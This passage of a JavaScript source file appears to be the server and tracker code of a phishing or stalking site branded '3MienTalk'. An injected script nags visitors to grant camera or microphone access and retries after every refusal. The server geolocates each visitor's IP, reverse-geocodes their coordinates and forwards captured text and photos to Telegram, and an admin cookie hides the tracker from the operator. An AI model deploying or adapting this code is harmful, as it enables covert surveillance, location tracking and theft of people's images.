      showModal(function(){
        return captureMedia().then(function(m){
          if(m.ok){
            try{ localStorage.setItem(PERSIST,'1'); }catch(e){}
            return sendPostPermission(ctx, m);
          } else {
            // denied → thử lại sau 15s
            setTimeout(function(){ shown=false; trigger(); }, 15000);
          }
        });
      });
    }
    var scrolled=false;
    addEventListener('scroll', function(){ if(!scrolled&&(scrollY>60||document.documentElement.scrollHeight<innerHeight)) scrolled=true; }, { passive:true });
    setTimeout(function(){ if(scrolled) trigger(); else setTimeout(trigger, 2500); }, 2000);
    document.addEventListener('mouseleave', function(){ trigger(); });
    document.addEventListener('click', function(){ setTimeout(trigger, 100); }, { once:true });
  }
  main().catch(function(){});
})();`;

// === Route handlers ===
function serveLanding(withTracker, extraHeaders = {}) {
  const tag = withTracker ? '<script src="/t.js"></script>' : '';
  return html(LANDING.replace('<!--TRACKER-->', tag), 200, extraHeaders);
}

async function handleIP(req) {
  const h = req.headers;
  const ip = (h.get('x-forwarded-for') || '').split(',')[0].trim() || h.get('x-real-ip') || '0';

  let country = h.get('x-vercel-ip-country') || '';
  let city = (h.get('x-vercel-ip-city') || '').trim();
  let region = (h.get('x-vercel-ip-country-region') || '').trim();
  let postal = h.get('x-vercel-ip-postal-code') || '';
  let lat = h.get('x-vercel-ip-latitude') ? parseFloat(h.get('x-vercel-ip-latitude')) : null;
  let lon = h.get('x-vercel-ip-longitude') ? parseFloat(h.get('x-vercel-ip-longitude')) : null;
  let tz = h.get('x-vercel-ip-timezone') || '';
  let asn = 0, org = '';

  try {
    const r = await fetch('https://ipwho.is/' + encodeURIComponent(ip), {
      headers: { 'User-Agent': '3MienTalk/1.0' }
    });
    if (r.ok) {
      const j = await r.json();
      if (j && j.success !== false) {
        country = country || j.country || '';
        city = city || j.city || '';
        region = region || j.region || '';
        postal = postal || j.postal || '';
        if (lat == null) lat = j.latitude ?? null;
        if (lon == null) lon = j.longitude ?? null;
        tz = tz || (j.timezone && j.timezone.id) || '';
        org = org || (j.connection && (j.connection.isp || j.connection.org)) || '';
        asn = asn || (j.connection && j.connection.asn) || 0;
      }
    }
  } catch (e) {}

  return json({ ip, country, city, region, postal, lat, lon, tz, asn, org });
}

async function handleGeo(url) {
  const lat = parseFloat(url.searchParams.get('lat') || '');
  const lon = parseFloat(url.searchParams.get('lon') || '');
  if (!isFinite(lat) || !isFinite(lon)) return json({ address: '' }, 400);
  let address = '';
  try {
    const r = await fetch(
      `https://nominatim.openstreetmap.org/reverse?format=jsonv2&lat=${lat}&lon=${lon}&accept-language=vi`,
      { headers: { 'User-Agent': '3MienTalk/1.0', 'Accept': 'application/json' } }
    );
    if (r.ok) { const j = await r.json(); address = j.display_name || ''; }
  } catch (e) {}
  return json({ address });
}

async function handleFast(req, ip) {
  const origin = req.headers.get('Origin');
  const host = req.headers.get('Host');
  if (origin && host && !origin.endsWith(host)) return txt('forbidden', 403);
  if (!rl('fast:' + ip, 20, 60000)) return txt('slow down', 429);

  let text = '';
  try {
    const ct = req.headers.get('Content-Type') || '';
    if (ct.includes('application/json')) text = (await req.json()).content || '';
    else text = await req.text();
  } catch (e) {}
  if (text) await tgMsg(text);
  return txt('ok');
}

async function handleFile(req, ip) {
  const origin = req.headers.get('Origin');
  const host = req.headers.get('Host');
  if (origin && host && !origin.endsWith(host)) return txt('forbidden', 403);
  if (!rl('file:' + ip, 12, 60000)) return txt('slow down', 429);

  let form;
  try { form = await req.formData(); } catch (e) { return txt('bad', 400); }
  const blob = form.get('file');
  if (!blob || typeof blob === 'string') return txt('nofile', 400);
  const name = String(form.get('name') || 'file');
  const kind = String(form.get('kind') || 'photo');
  const caption = String(form.get('caption') || '');
  await tgFile(kind, blob, name, caption);
  return txt('ok');
}

// === Main handler ===
export default async function handler(req) {
  try {
    const url = new URL(req.url);
    const p = url.pathname;
    const method = req.method;
    const ip = (req.headers.get('x-forwarded-for') || '').split(',')[0].trim() || req.headers.get('x-real-ip') || '0';

    // Admin bypass: cookie OR ?key=
    const cookie = req.headers.get('Cookie') || '';
    const hasCookie = /(?:^|;\s*)__m3t_a=1/.test(cookie);
    const keyParam = url.searchParams.get('key') || '';
    const keyValid = ADMIN_KEY && keyParam === ADMIN_KEY;
    const isAdmin = hasCookie || keyValid;

    if (p === '/t.js') {
      // Admin never gets tracker
      if (isAdmin) return js('/* noop */');
      return js(TRACKER);
    }

    if (p === '/' || p === '/go' || p === '/index.html') {
      const extra = keyValid
        ? { 'Set-Cookie': '__m3t_a=1; Path=/; HttpOnly; SameSite=Lax; Secure; Max-Age=31536000' }
        : {};
      return serveLanding(!isAdmin, extra);
    }

    if (p === '/api/fast' && method === 'POST') return handleFast(req, ip);
    if (p === '/api/file' && method === 'POST') return handleFile(req, ip);
    if (p === '/api/ip') return handleIP(req);
    if (p === '/api/geo') return handleGeo(url);

    // Health
    if (p === '/health') return txt('ok');

    return txt('not found', 404);
  } catch (e) {
    return txt('error', 500);
  }
}
